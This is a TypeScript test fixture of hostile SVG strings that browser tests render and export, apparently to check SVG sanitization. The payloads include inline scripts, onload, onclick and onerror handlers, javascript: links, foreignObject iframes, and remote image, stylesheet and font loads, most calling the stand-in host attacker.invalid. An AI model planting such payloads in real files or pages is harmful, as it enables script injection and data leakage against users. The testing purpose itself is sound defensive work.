// Hostile SVG files: browser/svg.spec.ts draws each as an image, and browser/export.spec.ts exports them.
export const NS = 'xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"';
export const BOX = '<rect width="120" height="60" fill="#2a7"/>';
// What each hostile file tries; window.__pwned is set by anything that runs.
export const HOSTILE: Record<string, string> = {
  script: `<svg ${NS} viewBox="0 0 120 60">${BOX}<script>top.__pwned = "script"; fetch("https://attacker.invalid/script");</script></svg>`,
  onload: `<svg ${NS} viewBox="0 0 120 60" onload="top.__pwned = 'onload'; fetch('https://attacker.invalid/onload')">${BOX}<rect width="9" height="9" onclick="top.__pwned = 'onclick'"/></svg>`,
  remote: `<svg ${NS} viewBox="0 0 120 60">${BOX}<image href="https://attacker.invalid/image.png" width="60" height="60"/><image xlink:href="https://attacker.invalid/xlink.png" width="60" height="60"/><use href="https://attacker.invalid/sprite.svg#a"/><use xlink:href="https://attacker.invalid/xsprite.svg#a"/></svg>`,
  link: `<svg ${NS} viewBox="0 0 120 60"><a href="https://attacker.invalid/link">${BOX}</a><a xlink:href="javascript:top.__pwned='link'"><rect x="60" width="60" height="60"/></a></svg>`,
  foreign: `<svg ${NS} viewBox="0 0 120 60">${BOX}<foreignObject width="120" height="60"><div xmlns="http://www.w3.org/1999/xhtml">Inside foreign markup<img src="https://attacker.invalid/foreign.png" onerror="top.__pwned = 'foreign'"/><iframe src="https://attacker.invalid/frame"></iframe><script>top.__pwned = "foreign script"</script></div></foreignObject></svg>`,
  style: `<?xml-stylesheet href="https://attacker.invalid/sheet.css"?><svg ${NS} viewBox="0 0 120 60"><style>@import url("https://attacker.invalid/import.css"); @font-face { font-family: X; src: url("https://attacker.invalid/font.woff2"); } text { font-family: X; } rect { fill: url("https://attacker.invalid/paint.svg#p"); }</style>${BOX}<text y="40">styled</text></svg>`,
};
